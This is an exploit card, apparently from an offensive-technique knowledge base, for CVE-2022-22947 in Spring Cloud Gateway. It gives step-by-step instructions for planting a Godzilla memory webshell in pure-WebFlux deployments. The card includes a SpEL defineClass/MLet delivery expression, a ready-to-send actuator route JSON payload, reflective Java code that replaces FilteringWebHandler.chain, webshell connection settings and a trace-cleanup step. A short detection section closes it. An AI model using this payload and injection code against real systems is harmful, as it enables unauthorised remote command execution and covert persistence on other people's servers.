---
id: web-java-expression-spel-spring-cloud-gateway-22947-webflux-filtermemshell
title: CVE-2022-22947 纯 WebFlux 内存马：SpEL defineClass 投递 WebFilter 马并替换 FilteringWebHandler.chain（无需 MVC）
type: scenario
domain: web
path: web/java/expression/spel
technique: gateway-22947-spel-defineclass-webflux-filter-memshell
aliases:
- 22947 WebFlux 内存马
- FilteringWebHandler 内存马
- 哥斯拉 Gateway 内存马
- doInject WebFilter
- java-object-searcher 定位 chain
- 纯 WebFlux 内存马
tags:
- java
- spring
- spring-cloud-gateway
- spel
- memshell
- webflux
- defineclass
- mlet
- godzilla
- cve-2022-22947
cve:
- CVE-2022-22947
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: 3.1.0 & <=3.0.0-3.0.6
verification:
  verified_by: verifier-V742
  verified_at: '2026-11-14T08:15:26+08:00'
  notes: '已对照原文与34张图逐张核对：01-09/16/17 为 22947 源码链（ShortcutConfigurable.getValue 的 #{}/StandardEvaluationContext → ShortcutType.normalize → ConfigurationService.normalizeProperties/bind → RouteDefinitionRouteLocator.lookup/combinePredicates/getFilters/convertToRoute），10-14 actuator 文档与路由创建/refresh、路由信息回显 uid=0，18-22 predicate 列表/RedirectTo 参数限制/Netty doOnChannelInit，23-27 WebFilter 与 DefaultWebFilterChain.initChain/FilteringWebHandler.chain，28 为 java-object-searcher 命中 DefaultLoopResources$EventLoop→…→chain 的完整路径（已按图补全 WebServerManager$DelayedInitializationHttpHandler），29-33 哥斯拉 pass/key/JavaDynamicPayload/JAVA_AES_BASE64、EncodeShell Base64、Success 与命令执行（/usr/local/openjdk-8），34 修复 commit（StandardEvaluationContext→GatewayEvaluationContext/forReadOnlyDataBinding），均与卡一致。affected_versions 按原文『Spring Cloud GateWay版本：3.1.0&<=3.0.0-3.0.6』已 set-versions 为 3.1.0 & <=3.0.0-3.0.6。dedup 边界审查：与 MVC 版 web-java-expression-spel-spring-cloud-gateway-22947-defineclass-mlet-memshell（cos 0.9398）共享 22947+defineClass+MLet+MLet
    投递，但后者 doInject(@requestMappingHandlerMapping,path) 依赖 spring-webmvc，纯 WebFlux 无该 Bean，注入动作与目标内存结构不同；与 web-java-framework-spring-webflux-filteringwebhandler-memshell（cos 0.9169）共享 FilteringWebHandler.chain 替换机制与哥斯拉协议，但后者明确以『已能执行 Java 代码』为前提，不含 22947 SpEL 投递链、参数注入点与本文参数化 doInject。新卡是两者组合出的纯 WebFlux 端到端链且给出 Success 实证，不属于任一既有卡的同一利用链，dedup_review 成立，保留并列。未验证点：未复跑；路径/描述符依赖 Spring Boot/Netty 版本；frontmatter 无 sources/source_url（来源 xz.aliyun.com/news/11834）。'
---

## 一句话结论

纯 WebFlux 的 Spring Cloud Gateway 没有 `RequestMappingHandlerMapping`，MVC 版的 defineClass 内存马（`doInject(@requestMappingHandlerMapping,'/path')`）无法使用；文章在 CVE-2022-22947 的 SpEL 表达式中用同样的 `ReflectUtils.defineClass + MLet` 投递一个 `WebFilter` 实现类，其静态无参 `doInject()` 按调试阶段用 java-object-searcher（字段名 `chain`）找到的对象路径，从当前线程对象图逐层反射定位 `FilteringWebHandler.chain`/`DefaultWebFilterChain`，重建把恶意 filter 放在首位的新链并反射写回，形成哥斯拉内存马（Godzilla `pass`/`key`、`JavaDynamicPayload`、`JAVA_AES_BASE64`），实测可连接并执行命令。

## 原理

- **入口仍是 22947**：actuator 保存路由时 `ShortcutConfigurable#getValue()` 对以 `#{` 开头、`}` 结尾的参数用 `StandardEvaluationContext` 做 SpEL 求值；predicates 的 `args` 经 `RouteDefinitionRouteLocator.lookup`、filters 的 `args` 经 `getFilters`/`loadGatewayFilters` 进入 `ConfigurationService.bind()` → `normalizeProperties()`，两条路径都能承载表达式。
- **为什么 MVC 版不可用**：MVC 版内存马依赖 `@requestMappingHandlerMapping` Bean 把处理器方法注册到 Spring MVC 映射表；纯 WebFlux Gateway 默认没有该 Bean，所以需要换成 WebFlux 的“过滤器链替换”注入点。
- **WebFlux 过滤模型**：`FilteringWebHandler` 持有 `private final DefaultWebFilterChain chain`；`DefaultWebFilterChain` 是递归链（`initChain` 从后往前构造，每层持有 `currentFilter` 与下一层 `chain`），请求进入 WebFlux 业务前按链依次执行 `filter()`。替换 `FilteringWebHandler.chain` 为新链即可让恶意 filter 成为所有请求的第一站。
- **对象图定位**：在请求/初始化线程内以 `Thread.currentThread()` 为根用 java-object-searcher `SearchRequstByBFS`（关键字为字段名 `chain`，黑名单排除 `java.io.File`）做 BFS，文章在 `DefaultLoopResources$EventLoop` 线程对象上命中路径：
  `group → threads[4] = NettyWebServer$1 → this$0 = NettyWebServer → handler = ReactorHttpHandlerAdapter → httpHandler = WebServerManager$DelayedInitializationHttpHandler → delegate = HttpWebHandlerAdapter → delegate = ExceptionHandlingWebHandler → delegate = FilteringWebHandler → chain = DefaultWebFilterChain`。最终 doInject 按该路径逐层反射复现（路径依赖 Spring Boot/Netty 版本的字段层级）。
- **重建链并写回**：取旧 chain 的 `handler` 与 `getFilters()`，复制为 `ArrayList` 并在索引 0 插入恶意 filter，`new DefaultWebFilterChain(handler, list)` 生成新链；反射清除 `FilteringWebHandler.chain` 的 `final` 位后赋值（JDK 8 环境）。
- **哥斯拉协议适配 WebFlux**：恶意 filter 检查固定 Authorization 头，读取表单参数 `pass`，AES 解密 + Base64 解码后：首次请求 `defineClass` payload 类并缓存（用 `Map<String,Object>` 代替 HttpSession），后续请求实例化 payload 按哥斯拉约定 `equals(arrOut)`/`equals(data)` 执行模块，输出 AES 加密 + Base64 并拼 MD5 左右缀，经 `DefaultDataBufferFactory` 写回响应。
- **SpEL 投递字节码**：`T(org.springframework.cglib.core.ReflectUtils).defineClass('Memshell', T(org.springframework.util.Base64Utils).decodeFromString('<class 的 Base64>'), new javax.management.loading.MLet(new java.net.URL[0], T(java.lang.Thread).currentThread().getContextClassLoader())).doInject()`——`defineClass` 返回 `Class`，SpEL 可在其上继续调用静态无参 `doInject()`，完成全部注入。

## 触发条件

- 目标存在 CVE-2022-22947：`POST /actuator/gateway/routes/{id}` 与 `POST /actuator/gateway/refresh` 可达且未认证。
- 目标为纯 WebFlux 架构的 Gateway（文章调试环境为 spring-cloud-gateway 3.1.0 + Netty），classpath 无 `MappingHandlerMapping` 需求。
- 攻击者能编译与目标 JDK 匹配的 `WebFilter` 类，并能把 Base64 字节码放进 SpEL 表达式（长度受请求体/日志限制，必要时压缩）。
- SpEL 求值环境允许 `T()`、`new`、`MLet`（Spring Cloud Gateway 默认带 cglib 与 JDK MLet）。
- 哥斯拉客户端与服务端 payload/加密器/密码一致。

## 利用步骤

1. 按基础 22947 流程验证 actuator 路由管理与 refresh 可用（见 `web-java-expression-spel-spring-cloud-gateway-22947-actuator-route-rce`）。
2. 编写 `Memshell` 类：实现 `WebFilter`，静态 `doInject()` 内完成“线程对象图定位 → 新链构造 → 反射替换 FilteringWebHandler.chain”；filter 内实现哥斯拉协议（Authorization 头校验、表单参数、AES/Base64、`Map` store）。
3. 编译后用 `T(org.springframework.util.Base64Utils).encodeToString(bytes)` 生成 Base64，拼出投递表达式。
4. 把表达式作为任意 filter 的字符串参数（例如 `AddResponseHeader` 的 `value`）提交路由，`uri`/`order` 必填：

```json
{
  "id": "first_route",
  "predicates": [],
  "filters": [{
    "name": "AddResponseHeader",
    "args": {
      "name": "x",
      "value": "#{T(org.springframework.cglib.core.ReflectUtils).defineClass('Memshell',T(org.springframework.util.Base64Utils).decodeFromString('<B64>'),new javax.management.loading.MLet(new java.net.URL[0],T(java.lang.Thread).currentThread().getContextClassLoader())).doInject()}"
    }
  }],
  "uri": "https://www.uri-destination.org",
  "order": 0
}
```

5. `POST /actuator/gateway/refresh` 触发 normalize/求值，内存马 filter 被插到链首。
6. 哥斯拉连接 `http://target:port/`：密码 `pass`、密钥 `key`、有效载荷 `JavaDynamicPayload`、加密器 `JAVA_AES_BASE64`，并在请求配置中加入对应 `Authorization` 头；测试连接返回 `Success!` 后即可执行命令/文件管理。
7. 清理路由定义减少痕迹；内存马随进程重启消失。

## PoC

投递表达式（文章原文形态，字节码已截断）：

```text
#{T(org.springframework.cglib.core.ReflectUtils).defineClass('Memshell',T(org.springframework.util.Base64Utils).decodeFromString('yv66vgAAA....'),new javax.management.loading.MLet(new java.net.URL[0],T(java.lang.Thread).currentThread().getContextClassLoader())).doInject()}
```

定位与替换链（文章调试所得路径）：

```text
DefaultLoopResources$EventLoop
 → group = ThreadGroup
 → threads = Thread[]
 → [4] = NettyWebServer$1
 → this$0 = NettyWebServer
 → handler = ReactorHttpHandlerAdapter
 → httpHandler = DelayedInitializationHttpHandler
 → delegate = HttpWebHandlerAdapter
 → delegate = ExceptionHandlingWebHandler
 → delegate = FilteringWebHandler
 → chain = DefaultWebFilterChain
```

```java
List<WebFilter> all = new ArrayList<>(chain.getFilters());
all.add(0, new Memshell());                       // 恶意 filter 置于首位
DefaultWebFilterChain newChain = new DefaultWebFilterChain(handler, all);
Field f = filteringWebHandler.getClass().getDeclaredField("chain");
f.setAccessible(true);
// 清除 final 后 set(filteringWebHandler, newChain)，再恢复 final
```

文章截图显示哥斯拉 `Success!` 且命令执行返回 Linux 主机信息（`/usr/local/openjdk-8`），证明内存马注入成功。

## 变体与关联

- MVC 版 defineClass/MLet 内存马（`doInject(@requestMappingHandlerMapping,'/nnmm')`）见 `web-java-expression-spel-spring-cloud-gateway-22947-defineclass-mlet-memshell`；本卡是其纯 WebFlux 替代路径，二者按目标架构二选一。
- WebFlux 过滤器链机制的深入分析见 `web-java-framework-spring-webflux-filteringwebhandler-memshell`；对象图搜索工具用法见 `java-memshell-thread-object-graph-field-search`。
- Netty 层注入点（`doOnChannelInit`）见 `web-java-component-netty-pipeline-memshell`；也可与 filter 马组合使用。
- 修复后 `StandardEvaluationContext` 换成只读绑定的 `GatewayEvaluationContext`，`T()`/`new` 不可用，内存马投递失败。

## 检测与防御

- 升级 Spring Cloud Gateway 修复版本；限制 actuator gateway 端点暴露与认证，禁止未授权路由创建/refresh。
- 监控 `POST /actuator/gateway/routes/*` 中含 `T(`、`defineClass`、`MLet`、Base64 大字符串的请求；审计新增/刷新路由。
- 运行时检测 `FilteringWebHandler.chain` 被替换、`allFilters` 中出现非应用来源的 filter 类；监控 `ClassLoader#defineClass` 与动态类定义。
- 哥斯拉 `JAVA_AES_BASE64` 流量特征（Authorization 头 + 表单参数 + MD5 左右缀）与异常路由访问日志。
- 在 JDK 17+ 上启用强封装、部署 RASP/Java Agent 做过滤器链完整性校验，增加内存马注入难度。
